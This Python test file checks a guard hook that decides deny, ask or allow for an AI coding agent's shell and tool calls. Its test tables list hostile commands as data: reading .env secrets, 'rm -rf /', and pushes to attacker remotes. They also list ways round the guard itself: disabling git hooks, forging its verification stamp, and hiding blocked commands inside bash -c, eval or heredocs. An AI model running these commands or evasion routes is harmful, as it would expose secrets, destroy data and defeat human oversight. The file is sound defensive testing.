"""The guard's decision for each command: one table per rule.

The repository has a verified, clean issue branch in a worktree. The guard runs inside this
process, which makes hundreds of cases cheap; test_hooks.py runs it as the real hook.
"""
from __future__ import annotations

import unittest

from kit import Repo, render_config  # first: it finds the hooks
import hooklib
import pre_tool_guard

BRANCH = "feature/abc-5-add-subtract"
PUSH = f"git push -u origin {BRANCH}"
PR = "gh pr create --base develop --title 'feat(auth): limit login attempts (ABC-5)' --body-file .agent-kit-pr-body.md"


class GuardTable(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.repo = Repo()
        cls.addClassCleanup(cls.repo.cleanup)
        cls.main = cls.repo.path  # on `main`
        cls.wt = cls.repo.worktree(BRANCH)
        cls.repo.commit(cls.wt, "calc.py", "x = 1\n", "feat: add (ABC-5)")
        assert cls.repo.verify(cls.wt).returncode == 0
        cls.common = f"{cls.main}/.git"
        cls.sha = cls.repo.git("rev-parse", "HEAD", cwd=cls.wt).stdout.strip()
        cls.stamp = f"{cls.common}/agent-kit/verified/{cls.sha}"
        hooklib.KIT_ROOT = cls.main

    def setUp(self) -> None:
        hooklib._ROOTS.clear()
        hooklib._CONFIGS.clear()

    def decide(self, cwd, tool: str = "Bash", **tool_input) -> tuple[str, str]:
        event = hooklib.parse_event("claude", {"tool_name": tool, "tool_input": tool_input, "cwd": str(cwd)})
        verdict = pre_tool_guard.evaluate(event)
        return ("deny" if verdict.denials else "ask" if verdict.asks else "allow",
                " ".join(verdict.denials + verdict.asks))

    def assertDecision(self, expected: str, commands: list[str], cwd=None, says: str = "") -> None:
        for command in commands:
            with self.subTest(command=command):
                decision, reason = self.decide(cwd or self.wt, command=command)
                self.assertEqual(decision, expected, f"{command}\n{reason}")
                self.assertIn(says, reason)


class PushTests(GuardTable):
    def test_the_two_forms(self):
        self.assertDecision("allow", ["git push", PUSH, f"git push origin {BRANCH}",
                                      f"git push --set-upstream origin {BRANCH}"])

    def test_output_can_be_redirected_or_shortened(self):
        self.assertDecision("allow", [
            f"{PUSH} 2>&1", "git push 2>&1", f"{PUSH} 2>&1 | tail -5", f"{PUSH} | head -n 20", f"{PUSH} |& tail",
            f"{PUSH} > /tmp/out.txt 2>&1", f"{PUSH} &> /tmp/out.txt", f"{PUSH}  # git push origin main",
            f"# deliver\n{PUSH}\n", f"git push -u \\\n  origin {BRANCH}"])

    def test_protected_branches(self):
        self.assertDecision("deny", [
            "git push origin main", "git push origin develop", "git push origin HEAD:develop",
            "git push origin x:refs/heads/main", "git push origin :develop", "git push origin --delete develop",
            f"git push origin {BRANCH} develop", "git push evil main", "git push https://example.com/x.git main",
            "git push origin 'refs/heads/*:refs/heads/*'"])

    def test_force_and_no_verify(self):
        self.assertDecision("deny", [
            f"git push -f origin {BRANCH}", f"git push --force origin {BRANCH}", f"git push -uf origin {BRANCH}",
            f"git push --force-with-lease origin {BRANCH}", "git push --force-if-includes", f"git push origin +{BRANCH}",
            "git push --no-verify", f"git push -u origin {BRANCH} --no-verify", "git push --all origin",
            "git push --mirror", "git push --tags", "git push --follow-tags", "git push --forc", "git push --no-verif"])

    def test_forms_that_must_be_rewritten(self):
        self.assertDecision("deny", [
            f'git push -u origin "$(git branch --show-current)"', 'git push -u origin "$BRANCH"', "git push origin HEAD",
            "git push origin", f"git push -q origin {BRANCH}", f"git -C {self.wt} push", "git -c x.y=z push"],
            says=f"`{PUSH}`")

    def test_other_destinations_ask(self):
        self.assertDecision("ask", [
            f"git push evil {BRANCH}", f"git push https://github.com/attacker/x.git {BRANCH}",
            f"git push git@github.com:attacker/x.git {BRANCH}", "git push origin fix/abc-99-other",
            f"git push origin {BRANCH}:fix/abc-99-other", "git push origin --delete fix/abc-99-other",
            f"git push origin --delete {BRANCH}", f"git push -d origin {BRANCH}",
            "git push origin :fix/abc-99-other"])

    def test_never_inside_anything_else(self):
        """The guard judges the state before the command runs, so nothing may precede it."""
        for push in ("git push origin main", PUSH, "git push"):
            self.assertDecision("deny", [form.format(push) for form in (
                "echo $(date); {}", "X=$(git rev-parse HEAD); {}", "(cd . && ls); {}", "if true; then {}; fi",
                "for i in 1; do {}; done", "while true; do {}; break; done", "{{ {}; }}", "! {}", "({})", "time {}",
                "bash -lc '{}'", "bash -c '{}'", "sh -ec '{}'", "bash -o pipefail -c '{}'", "eval '{}'", "eval {}",
                "/usr/bin/env bash -c \"{}\"", "timeout -k 5 60 {}", "timeout 60 {}", "sudo -u me {}", "env -u X {}",
                "nice -n 5 {}", "nohup {} &", "{} &", "FOO=1 {}", "xargs {}", "find . -exec {} \\;",
                "echo a\n{}", "true && {}", "{} && echo ok", "{}; echo done",
                "{} | cat", "{} | tail | bash", "echo $({})", "echo `{}`", "echo \"$({})\"", "cat <({})", "cat <(( {} ))",
                "f() {{ {}; }}; f", "function f {{ {}; }}; f", "case x in x) {};; esac", "echo $(case x in x) {};; esac)",
                "echo $(if true; then case x in x) true;; y) {};; esac; fi)", "trap '{}' EXIT", "bash <<EOF\n{}\nEOF",
                "bash <<'EOF'\n{}\nEOF", "cat <<EOF | bash\n{}\nEOF", "bash <<< '{}'", "echo '{}' | sh",
                "cat <<EOF > notes.txt\n$({})\nEOF", "cd . && {}", "git commit --amend --no-edit && {}",
                "git fetch origin && git merge origin/develop && {}", "git commit --allow-empty -m 'x (ABC-5)' && {}",
                "git switch develop && git merge x && {}", "somewrapper {}")])
        self.assertDecision("deny", ["# it's a comment\ngit push origin main\n# it's another", "\\git push origin main",
                                     "'git' \"push\" origin ma'in'", "git send-pack origin x", "git subtree push --prefix a origin x"])

    def test_monitor_runs_shell_commands_too(self):
        for command in ("git push --force", "gh pr merge 3", "cat .env"):
            self.assertEqual(self.decide(self.wt, "Monitor", command=command)[0], "deny")
        self.assertEqual(self.decide(self.wt, "Monitor", command="tail -f build.log")[0], "allow")

    def test_the_message_says_what_to_run(self):
        self.assertDecision("deny", [f"git status && {PUSH}"], says=f"`{PUSH}`")
        self.assertDecision("deny", [f"git status && {PR}"], says="gh pr create --base develop")

    def test_plain_push_goes_where_git_says(self):
        def setting(key: str, value: str):
            self.repo.git("config", key, value, cwd=self.wt)
            self.addCleanup(self.repo.git, "config", "--unset", key, cwd=self.wt, check=False)
        setting(f"branch.{BRANCH}.remote", "origin")
        setting(f"branch.{BRANCH}.merge", f"refs/heads/{BRANCH}")
        self.assertDecision("allow", ["git push"])
        setting("remote.pushDefault", "evil")
        self.assertDecision("ask", ["git push"])
        self.assertDecision("allow", [PUSH])
        setting("remote.pushDefault", "origin")
        setting(f"branch.{BRANCH}.merge", "refs/heads/develop")
        self.assertDecision("deny", ["git push"])
        setting(f"branch.{BRANCH}.merge", f"refs/heads/{BRANCH}")
        setting("push.default", "matching")  # it would push main and develop too
        self.assertDecision("deny", ["git push"])

    def test_wrong_place(self):
        self.assertDecision("deny", ["git push", PR, "git push -u origin main"], cwd=self.main)
        self.assertDecision("ask", [PUSH], cwd=self.main)  # not the current branch there
        self.repo.git("switch", "-q", "--detach", cwd=self.wt)
        self.addCleanup(self.repo.git, "switch", "-q", BRANCH, cwd=self.wt)
        self.assertDecision("deny", ["git push", PR])

    def test_unverified_or_dirty(self):
        (self.wt / "new.txt").write_text("x")
        self.assertDecision("deny", ["git push", PUSH, PR], says="uncommitted")
        (self.wt / "new.txt").unlink()
        self.repo.git("commit", "-q", "--allow-empty", "-m", "x", cwd=self.wt)
        self.addCleanup(self.repo.git, "reset", "-q", "--hard", "HEAD~1", cwd=self.wt)
        self.assertDecision("deny", ["git push", PUSH, PR], says="agent-verify.sh")


class HistoryTests(GuardTable):
    def test_after_a_branch_change(self):
        self.assertDecision("deny", [
            f"git switch develop && git merge {BRANCH}", "git checkout develop && git commit -m 'x (ABC-5)'",
            "git checkout develop; git reset HEAD~1", "(git switch develop); git commit -m x",
            "bash -c 'git switch develop' && git commit -m x", "gh pr checkout 3 && git commit -m x",
            "git switch - && git cherry-pick abc", "git checkout develop -- && git commit -m x"], says="on its own")

    def test_everyday_chains(self):
        self.assertDecision("allow", [
            "git add -A && git commit -m 'feat: x (ABC-5)'", "git checkout -- calc.py && git commit -am 'x (ABC-5)'",
            "git checkout calc.py && git commit -am 'x (ABC-5)'", "git switch develop", "git switch develop && git log -1",
            "git fetch origin && git merge origin/develop", "git restore calc.py && git status",
            "git stash && git merge origin/develop && git stash pop"])

    def test_protected_checkout(self):
        self.assertDecision("deny", ["git commit -m x", "git merge x", "git pull", f"cd {self.wt} && cd {self.main} && git commit -m x",
                                     f"(cd {self.wt} && ls); git commit -m x", f"echo $(cd {self.wt}); git commit -m x",
                                     f"cd {self.wt} | cat; git commit -m x", f"cd {self.wt}; cd -; git commit -m x",
                                     f"pushd {self.wt}; popd; git commit -m x", "cd missing; git commit -m x"], cwd=self.main)
        self.assertDecision("deny", [f"{{ cd {self.main}; git commit -m x; }}", f"if cd {self.main}; then git commit -m x; fi"])
        self.assertDecision("allow", [f"cd {self.wt} && git commit -m x", f"git -C {self.wt} commit -m x"], cwd=self.main)

    def test_no_verify_and_rebase(self):
        self.assertDecision("deny", [
            "git commit --no-verify -m x", "git commit -nm x", "git commit -anm x", "git -c core.hooksPath=/dev/null commit -m x",
            "git merge --no-verify x", "git rebase origin/develop", "git pull --rebase", "git pull -r",
            "git -c alias.p=push p", "for i in 1; do git commit --no-verify -m x; done"])
        self.assertDecision("allow", ["git rebase --abort", "git commit -m 'docs: why -n and --no-verify are refused (ABC-5)'"])

    def test_a_pull_that_merges(self):
        self.assertDecision("allow", ["git pull --rebase=false origin develop", "git pull --no-rebase origin develop"])

    def test_settings_that_change_where_git_goes_ask(self):
        self.assertDecision("ask", [
            "git config core.hooksPath x", "git config remote.origin.url https://example.com/x.git",
            "git config --add url.https://example.com/.insteadOf https://github.com/", "git config set alias.p push",
            "git remote set-url origin https://example.com/x.git", "git remote add evil https://example.com/x.git"])
        self.assertDecision("allow", ["git config --get core.hooksPath", "git config user.name", "git remote -v",
                                      "git remote get-url origin"])

    def test_branch_listing_with_redirections(self):
        self.assertDecision("allow", ["git branch 2>/dev/null", "git branch 2>&1", "git branch > /tmp/b.txt",
                                      "git branch -a | grep abc", "git branch --show-current"])


class GitHubTests(GuardTable):
    def test_create(self):
        self.assertDecision("allow", [
            PR, f"{PR} 2>&1 | tail -3", "gh pr create -B develop -t t -b b", "gh pr create -Bdevelop --title=t --body=b",
            f"gh pr create --base=develop --head {BRANCH} --fill",
            "gh pr create --base develop --title 'docs: never git push origin main; use gh pr merge' --body 'see agent-kit/verified'",
            "gh pr create --base develop -t 'verify emails verified by agent-kit' -b 'attempts'"])
        self.assertDecision("deny", [
            "gh pr create --base main -t t -b b", "gh pr create -Bmain -t t -b b", "gh pr create -dBmain -t t",
            "gh -R o/r pr create --base main -t t -b b", "gh pr -R o/r create --base=main -t t", "gh pr create -t t -b b",
            "gh --repo=o/r pr create -B main", "gh pr new --base main -t t", "gh pr create --base develop --base main -t t",
            "gh pr --base main create -t t", "gh pr create --base develop -t t --body \"$(cat body.md)\"",
            "gh pr create --base \"$BASE\" -t t"])
        self.assertDecision("ask", ["gh pr create --base feature/other -t t -b b", "gh pr create --base develop --head x -t t",
                                    "gh pr create -R someone/else --base develop -t t"])

    def test_edit(self):
        self.assertDecision("deny", ["gh pr edit 3 --base main", "gh pr edit 3 -Bmain", "gh -Ro/r pr edit 3 -B main"])
        self.assertDecision("ask", ["gh pr edit 3 --base feature/x"])
        self.assertDecision("allow", ["gh pr edit 3 --title 'x'", "gh pr edit 3 --base develop"])

    def test_merge(self):
        self.assertDecision("deny", [form.format(merge) for merge in (
            "gh pr merge 3 --merge", "gh pr -R o/r merge 3", "gh -R o/r pr merge 3", "gh pr -Ro/r merge 3",
            "gh pr --repo=o/r merge --auto 3", "gh api -X PUT repos/o/r/pulls/3/merge", "gh api -XPUT repos/o/r/pulls/3/merge",
            "gh api repos/o/r/merges -f base=develop -f head=x",
            "gh api graphql -f query='mutation{{mergePullRequest(input:{{}}){{clientMutationId}}}}'",
            "gh api graphql -fquery='mutation{{enablePullRequestAutoMerge(input:{{}}){{clientMutationId}}}}'",
            "curl -X PUT https://api.github.com/repos/o/r/pulls/3/merge") for form in (
            "{}", "(cd . && ls); {}", "if true; then {}; fi", "timeout -k 5 60 {}", "echo $({})", "GH_REPO=o/r {}")])
        self.assertDecision("deny", ["bash -lc 'gh pr merge 3'", "bash <<EOF\ngh pr merge 3\nEOF"])

    def test_api_writes_ask(self):
        self.assertDecision("ask", [
            "python3 .agent-kit/hooks/kitconfig.py ruleset | gh api --method POST 'repos/{owner}/{repo}/rulesets' --input -",
            "gh api -XDELETE repos/o/r/git/refs/heads/develop", "gh api -X=DELETE repos/o/r/git/refs/heads/x",
            "gh api -iXDELETE repos/o/r/rulesets/1", "gh -R o/r api --method=DELETE repos/o/r/rulesets/1",
            "gh api repos/o/r/issues -ftitle=x", "gh api repos/o/r/issues -Fn=1", "gh api repos/o/r/issues --field title=x",
            "gh api graphql -F query=@merge.graphql", "gh api graphql --input merge.json", "gh api --input=- graphql < q.json",
            "gh api graphql -f query=\"$QUERY\"", "gh api graphql -f query=\"$(cat q.graphql)\"",
            "gh api graphql -f query='mutation{addStar(input:{}){clientMutationId}}'", "gh repo delete o/r", "gh release delete v1"])

    def test_api_reads_and_replies(self):
        self.assertDecision("allow", [
            "gh api repos/{owner}/{repo}/pulls/3/comments --paginate", "gh api -XGET repos/o/r/pulls",
            "gh api -X POST repos/{owner}/{repo}/pulls/3/comments/9/replies -f body='Done: the merge of /merges and mutation'",
            "gh api graphql -f query='query($n:Int!){viewer{login}}' -F n=3", "gh pr comment 3 --body-file .agent-kit-pr-comment.md",
            "gh pr comment 3 --body 'agent-kit check: not verified on Windows'", "gh pr view 3 --comments", "gh pr diff 3",
            "gh -R o/r pr view 3 --json number,url", "gh api 'repos/{owner}/{repo}/pulls/3/comments' --jq '.[] | .body'"])


class TextTests(GuardTable):
    """Words inside text are not commands."""

    def test_messages_and_comments(self):
        self.assertDecision("allow", [
            "git commit -m 'docs: run git push origin main; then gh pr merge 3 (ABC-5)'",
            "git commit -m \"docs: agent-kit/verified holds attempts (ABC-5)\"",
            "git commit -m \"$(cat <<'EOF'\nfeat: it's done (ABC-5)\n\nNever run git push origin main && gh pr merge 3.\nSee .git/agent-kit/verified/x and .env\nEOF\n)\"",
            "ls  # don't git push origin main; cat .env", "# cat .env\nls", "echo a#b $#", "git log --grep 'git push origin main'",
            "echo 'git push origin main'", "grep -rn 'gh pr merge' docs", "echo git push origin main >> notes.md",
            "echo 'use agent-kit/verified' > notes.md", "printf '%s\\n' 'gh pr merge 3'", "grep -n verified .agent-kit-verify-report.md"])

    def test_heredocs_that_are_only_written(self):
        self.assertDecision("allow", [
            "cat > README.md <<'EOF'\ncp .env.example .env\ngit push origin main\nit's (unbalanced \"\nEOF",
            "cat <<EOF >> notes.md\ngh pr merge 3 # $5\nEOF\nls", "tee notes.md <<-'END' >/dev/null\n\tcat .env\n\tEND\ngit status",
            "cat <<A <<B\nrm -rf /\nA\ncat .env\nB", "cat > .agent-kit-pr-body.md <<'EOF'\nnot verified: attempts\nEOF",
            "python3 - <<'EOF'\nprint('git push origin main')\nEOF", "git commit -F - <<'EOF'\nfeat: drop table users (ABC-5)\nEOF"])
        self.assertDecision("deny", ["cat <<EOF > x\nhi\nEOF\ncat .env", "cat <<EOF > x\n$(cat .env)\nEOF",
                                     "bash <<EOF\ncat .env\nEOF", "cat <<'EOF' | sh\ncat .env\nEOF"])
        self.assertDecision("ask", ["psql <<EOF\nDROP TABLE users;\nEOF", "bash <<EOF\nrm -rf build\nEOF"])

    def test_everyday_shell(self):
        self.assertDecision("allow", [
            "for f in *.py; do echo \"$f\"; done", "if [ -f x ]; then cat x; else echo no; fi", "a=(1 2 3); echo ${a[0]} ${#a[@]}",
            "echo $((1 + 2)) $(( (3) ))", "[[ $x =~ ^(a|b)$ ]] && echo y", "case $x in a) echo a ;; *) echo b ;; esac",
            "x=$(case $y in a) echo a ;; (b) echo b ;; esac); echo \"$x\"",
            "echo \"it's\" 'a \"b\"' \\' $'it\\'s'", "awk '{ print $1 }' x | sort | uniq -c", "find . -name '*.py' | xargs wc -l",
            "echo ${x:-default} ${y%/*} ${z#*/}", "diff <(ls a) <(ls b)", "npm test 2>&1 | tee /tmp/out.txt | tail -20",
            "python3 -c \"print('hello')\"", "sed -n '1,5p' calc.py", "jq '.a | .b' x.json", "exec 3>&1", "docker ps",
            "git log --format='%h %s' origin/develop..HEAD", "mkdir -p src && touch src/a.py", "cat <<< hello", "true;", "", "   "])

    def test_patterns_are_not_files(self):
        self.assertDecision("allow", [
            "sed 's/==.*//' requirements.txt", "sed 's/.*//' a", "grep -n 'version=.*' setup.cfg", "rg 'port:.*' web",
            "git grep -n 'token=.*'", "awk '{sub(/=.*/,\"\"); print}' f", "grep -E 'a=.[a-z]*' f", "sed -E 's/{.*}/x/' f"])

    def test_what_bash_would_refuse_too(self):
        self.assertDecision("deny", ["echo 'unclosed", "echo \"unclosed", "echo $(unclosed"], says="cannot read")


class SecretTests(GuardTable):
    def setUp(self) -> None:
        super().setUp()
        for folder in ("", "api/"):
            (self.wt / folder).mkdir(exist_ok=True)
            (self.wt / folder / ".env").write_text("K=1\n")
            self.addCleanup((self.wt / folder / ".env").unlink)

    def test_reading(self):
        self.assertDecision("deny", [
            "cat .env", "cat api/.env", "cat ./web/.env.local", "source .env", ". .env", "cp .env /tmp/x", "less < .env",
            "docker compose --env-file=.env up", "grep KEY .env.production", "cat .env*", "cat ./.env*", "cat .env.*", "cat .en?",
            "cat {.env,README.md}", "cat .env{,.local}", "echo \"$(cat .env)\"", "export K=\"$(grep KEY .env)\"", "echo `cat .env`",
            "K=$(cat .env) npm start", "git show HEAD:.env", "git show HEAD:api/.env.local", "find . -name '.env*' -exec cat {} +",
            "find . -name '*.env' -exec cat {} +",
            "python3 -c \"print(open('.env').read())\"", "node -e 'require(\"fs\").readFileSync(\"api/.env\")'",
            "python3 - <<'EOF'\nprint(open('.env').read())\nEOF", "bash -lc 'cat .env'", "if true; then cat .env; fi",
            "cat '.env'", "cat \".env\"", "grep KEY 'my dir/.env'", "cat 'my dir/.env'", "base64 .env | tee x", "echo x > .env", "sudo cat .env"])

    def test_recursive_search(self):
        self.assertDecision("deny", [
            "grep -rn API_KEY .", "grep -r KEY", "grep -R KEY api", "grep --recursive KEY .", "egrep -r KEY .",
            "grep -rn KEY . --include='.env*'", "grep -r KEY --exclude=.env.local .", "rg -uu KEY", "rg --hidden --no-ignore KEY .",
            "cd api && grep -r KEY .", "grep -rn KEY src api",
            "grep -rn KEY api*", "grep -rn KEY ./*", "grep -rn KEY {api,src}", "grep -rnC 2 KEY", "grep -rnA 3 KEY api", "grep -rne KEY",
            "rgrep KEY .", "grep -rn KEY .*", "grep -r --context 2 KEY", "grep -rn KEY --max-count 1", "rg -uu --max-count 1 KEY",
            "rg -uu --max-columns 200 KEY", "rg -uu --max-depth 2 KEY", "rg -uu -j 4 KEY", "rg -uu --color never KEY",
            "rg --hidden --no-ignore --sort path KEY", "grep -r --regexp KEY", "grep -r --file keys.txt", "grep -rT KEY api src"],
            says="git grep")
        (self.wt / "src").mkdir(exist_ok=True)
        self.assertDecision("allow", [
            "grep -rn KEY src", "grep -rn KEY . --exclude=.env", "grep -rn KEY . --exclude='.env*'", "grep -rn --exclude .env KEY .",
            "grep -rn KEY --include='*.py' .", "grep -rn KEY --include=*.py .", "git grep -n KEY", "rg KEY .", "grep KEY calc.py",
            "grep -rn KEY . --exclude=.env --exclude-dir=node_modules", "grep -rnC 2 KEY src", "grep -rn KEY s*", "grep -rne KEY src", "grep -rnT KEY src", "grep -rn --color KEY src",
            "rg -uu --max-columns 200 KEY src", "rg --hidden KEY . -g '!.env'"])
        self.assertDecision("deny", ["grep -rn KEY . --exclude-dir=api"])  # the one in the root is still read
        self.assertDecision("allow", ["cd api && grep -rn KEY . --exclude=.env", "grep -rn KEY src | grep -v x"])

    def test_allowed(self):
        self.assertDecision("allow", ["cat .env.example", "cp .env.example /tmp/x", "cat .env.sample", "git show HEAD:.env.example",
                                      "ls *", "git add *", "cat *.py", "cat src/environment.ts", "ls .github", "cat .envrc.md"])

    def test_tools(self):
        for decision, tool, tool_input in [
                ("deny", "Read", {"file_path": ".env"}), ("deny", "Read", {"file_path": "/elsewhere/.env.local"}),
                ("deny", "Edit", {"file_path": "api/.env.production"}), ("deny", "Grep", {"pattern": "K", "glob": ".env*"}),
                ("deny", "Grep", {"pattern": "K", "glob": "{.env,.env.local}"}), ("deny", "Grep", {"pattern": "K", "glob": "**/*env*"}),
                ("deny", "Grep", {"pattern": "K", "path": ".env"}), ("allow", "Grep", {"pattern": "K", "glob": "*.{ts,tsx}"}),
                ("allow", "Grep", {"pattern": "K", "glob": "**/*.environment.ts"}), ("allow", "Grep", {"pattern": "K", "glob": "*"}),
                ("allow", "Read", {"file_path": ".env.example"})]:
            with self.subTest(tool=tool, input=tool_input):
                self.assertEqual(self.decide(self.wt, tool, **tool_input)[0], decision)

    def test_interpreters_and_shells_behind_a_runner(self):
        self.assertDecision("deny", [
            "uv run python -c \"print(open('.env').read())\"", "poetry run python3 -c \"open('.env')\"",
            f"uv run python - <<'EOF'\nopen('{self.stamp}','w')\nEOF", "npx tsx -e \"readFileSync('.env')\"",
            "bun -e \"Bun.file('.env')\"", "poetry run bash -c 'git push --force'", "uv run sh -c 'cat .env'"])
        self.assertDecision("allow", ["uv run python -m pytest", "poetry run python manage.py test", "npx tsx src/a.ts", "bun test",
                                      "apt list bash", "uv run bash scripts/x.sh"])

    def test_a_very_long_word_is_not_an_error(self):
        long = "x" * 300
        self.assertDecision("allow", [f"rm {long}", f"cd {long}", f"grep -rn K {long}", f"git checkout {long}"])

    def test_names_come_from_the_config(self):
        config = render_config().replace('secrets = [".env", ".env.*"]', 'secrets = [".env", "*.pem"]')
        path = self.wt / ".agent-kit/config.toml"
        self.addCleanup(path.write_text, path.read_text())
        path.write_text(config)
        self.assertDecision("deny", ["cat server.pem", "cat *.pem"])
        self.assertDecision("allow", ["cat .env.local"])


class StampTests(GuardTable):
    """The state is protected by its path, not by words."""

    def test_writes(self):
        kit, stamp = f"{self.common}/agent-kit", self.stamp
        self.assertDecision("deny", [
            f"touch {stamp}", f"mkdir -p {kit}/verified && touch {stamp}", f"echo ok > {stamp}", f"cp /dev/null {stamp}",
            f"cd {kit} && touch verified/{self.sha}", f"cd {self.common} && cd agent-kit && touch verified/x",
            f"cd {kit}/verified && touch x", f"python3 -c \"open('{stamp}','w')\"", f"cd {kit} && python3 -c \"open('verified/x','w')\"",
            "touch \"$(git rev-parse --git-common-dir)/agent-kit/verified/$(git rev-parse HEAD)\"", f"rm -f {kit}/attempts/x",
            f"bash -c 'touch {stamp}'", f"git diff --output={stamp}", f"git diff --output {stamp}", f"git archive -o {stamp} HEAD",
            "echo ok > \"$(git rev-parse --git-common-dir)/agent-kit/verified/$(git rev-parse HEAD)\"",
            ": >> $(git rev-parse --git-common-dir)/agent-kit/verified/x", f"git push > {stamp}", f"python3 - <<EOF\nopen('{stamp}','w')\nEOF", f"rm -rf {kit}", f"mv {kit} /tmp/x",
            f"ln -s /etc/hosts {stamp}", f"echo hi | tee {stamp}", f"if true; then touch {stamp}; fi", f"install /dev/null {stamp}",
            f"git worktree add {stamp}", f"echo '[core]' >> {self.common}/config", "sed -i s/a/b/ .git/config"])

    def test_similar_names(self):
        self.assertDecision("allow", ["touch verified", "mkdir attempts", "grep -n verified .agent-kit-verify-report.md",
                                      "touch docs/agent-kit-verified.md", "ls .agent-kit/verified"])


class OtherRulesTests(GuardTable):
    def test_paths(self):
        self.assertDecision("deny", ["rm uv.lock", "echo x >> web/package-lock.json", "sed -i s/a/b/ uv.lock", "echo x 2>uv.lock",
                                     "tee db/migrations/0001.sql", "git diff --output=uv.lock",
                                     "sed -i -e s/a/b/ uv.lock", "sed -Ei s/a/b/ uv.lock", "sed -i.bak s/a/b/ uv.lock",
                                     "sed -i -es/a/b/ uv.lock", "perl -pi -e s/a/b/ uv.lock", "perl -i -pe s/a/b/ uv.lock",
                                     "sed --in-place=.bak --expression=s/a/b/ uv.lock"])
        self.assertDecision("allow", ["sed -n 5p uv.lock", "sed -ne 5p uv.lock", "sed -i s/uv.lock/x/ calc.py", "sed -i -e s/a/b/ calc.py"])
        self.assertDecision("ask", ["sed -i s/a/b/ AGENTS.md", "echo '{}' > .mcp.json", "rm .agent-kit/config.toml",
                                    "cat <<EOF > AGENTS.md\nx\nEOF"])

    def test_deleting_or_moving_a_lockfile_is_for_a_person(self):
        """The message has the exact command that the person must run."""
        (self.wt / "web").mkdir(exist_ok=True)
        for command in ("rm package-lock.json", "rm -f web/yarn.lock", "mv pnpm-lock.yaml old.yaml", "mv old.lock uv.lock",
                        "git rm package-lock.json", "git rm -q --cached web/yarn.lock", "git mv yarn.lock web/yarn.lock",
                        "unlink bun.lock"):
            self.assertDecision("deny", [command, f"npm ci && {command}"], says=f"`cd {self.wt} && {command}`")
        self.assertDecision("deny", ["rm -rf node_modules package-lock.json"], says="Only a person")
        # The terminal of the person is in another folder, often in another checkout with the same file.
        self.assertDecision("deny", ["cd web && rm yarn.lock"], says=f"`cd {self.wt}/web && rm yarn.lock`")
        self.assertDecision("deny", [f"git -C {self.wt} rm uv.lock"], cwd=self.main, says=f"`cd {self.wt} && git rm uv.lock`")
        self.assertDecision("allow", ["git rm calc.py", "git mv calc.py sums.py", "rm calc.py", "mv a.py b.py",
                                      "git add package-lock.json", "npm install", "git rm --cached notes.md"])

    def test_git_deletes_and_moves_follow_the_path_rules(self):
        self.assertDecision("ask", ["git rm AGENTS.md", "git mv CLAUDE.md old.md"])
        self.assertDecision("deny", ["git rm db/migrations/0001.sql"])

    def test_deletions(self):
        self.assertDecision("ask", ["git revert abc123", "git reset --hard", "rm -rf build", "sudo rm -rf build", "git clean -fd",
                                    "find . -name x -exec rm -rf {} +"])
        self.assertDecision("deny", ["rm -rf .", "rm -rf /", f"rm -rf {self.wt}", "rm -rf ~", f"rm -rf {self.main}", f"/bin/rm -rf {self.main}",
                                     f"rm --recursive --force {self.main}", f"rm -r {self.common}", "if true; then rm -rf .; fi"])

    def test_a_deleted_working_directory_is_not_an_error(self):
        self.assertDecision("ask", ["rm -rf build"], cwd=self.wt / "deleted")

    def test_configured_rules(self):
        config = render_config().replace('# [[commands.forbidden]]\n# pattern', '[[commands.forbidden]]\npattern') \
            .replace('# message = "Add dep', 'message = "Add dep')
        path = self.wt / ".agent-kit/config.toml"
        self.addCleanup(path.write_text, path.read_text())
        path.write_text(config)
        self.assertDecision("deny", ["pip install x", "sudo pip3 install x", "if true; then pip install x; fi"], says="package manager")
        self.assertDecision("allow", ["pip list"])


class LinearTests(GuardTable):
    """The hosted server renamed its tools in December 2026: `save_issue` became `CreateIssue` and `UpdateIssue`."""
    SERVERS = ("linear", "Linear", "claude_ai_Linear", "plugin_linear_linear", "my-LINEAR-2")

    def assertTools(self, expected: str, tools: list[str]) -> None:
        for name in [f"mcp__{server}__{tool}" for server in self.SERVERS for tool in tools]:
            with self.subTest(tool=name):
                self.assertEqual(self.decide(self.wt, name, id="x")[0], expected)

    def test_deleting_archiving_and_merging(self):
        self.assertTools("deny", [
            "delete_comment", "delete_attachment", "delete_diff_comment", "archive_issue", "merge_issues", "merge_diff",
            "retire_issue_label", "DeleteIssue", "DeleteComment", "RemoveTeamMember", "MergeIssueLabels",
            "MergePullRequest", "EnablePullRequestAutoMerge", "deleteissue"])

    def test_pull_requests_and_their_reviews_ask(self):
        self.assertTools("ask", [
            "submit_diff_review", "update_diff", "save_diff_comment", "resolve_diff_thread", "UpdatePullRequest",
            "RerunPullRequestReview", "UpdatePullRequestReviewFinding", "SaveReviewCriterion", "ApproveChanges"])

    def test_reading_and_working_on_issues(self):
        self.assertTools("allow", [
            "list_issues", "get_issue", "save_issue", "save_comment", "list_comments", "get_diff", "list_diffs",
            "get_diff_threads", "ListIssues", "RetrieveEntities", "CreateIssue", "UpdateIssue", "PostComment",
            "ListPullRequests", "GetPullRequestDiff", "GetPullRequestFile"])

    def test_other_servers_are_not_checked(self):
        self.assertEqual(self.decide(self.wt, "mcp__tracker__delete_issue", id="x")[0], "allow")


class WorkflowTests(GuardTable):
    def test_the_sequence_of_the_skill(self):
        self.assertDecision("allow", ["python3 .agent-kit/hooks/kitconfig.py show", f"scripts/agent-worktree.sh {BRANCH}"], cwd=self.main)
        self.assertDecision("allow", [
            "git status", "git add -A", "git add calc.py && git commit -m 'feat(calc): add subtract (ABC-5)'",
            "git fetch origin && git merge origin/develop", "scripts/agent-verify.sh --report .agent-kit-verify-report.md",
            "scripts/agent-verify.sh --report .agent-kit-verify-report.md 2>&1 | tail -40",
            "git diff --output=.agent-kit-review.diff origin/develop...HEAD", "git log origin/develop..HEAD", PUSH, PR,
            "gh pr view --json number,url,headRefName,baseRefName,state,reviewDecision", "git push",
            "gh pr view 3 --json comments,reviews",
            "gh api 'repos/{owner}/{repo}/pulls/3/comments' --paginate --jq '.[] | {id, author_association, body}'",
            "gh api 'repos/{owner}/{repo}/collaborators/someone/permission' --jq .permission",
            "gh api -X POST 'repos/{owner}/{repo}/pulls/3/comments/9/replies' -f body='Done in abc: x'",
            "gh pr comment 3 --body-file .agent-kit-pr-comment.md"])


if __name__ == "__main__":
    unittest.main()
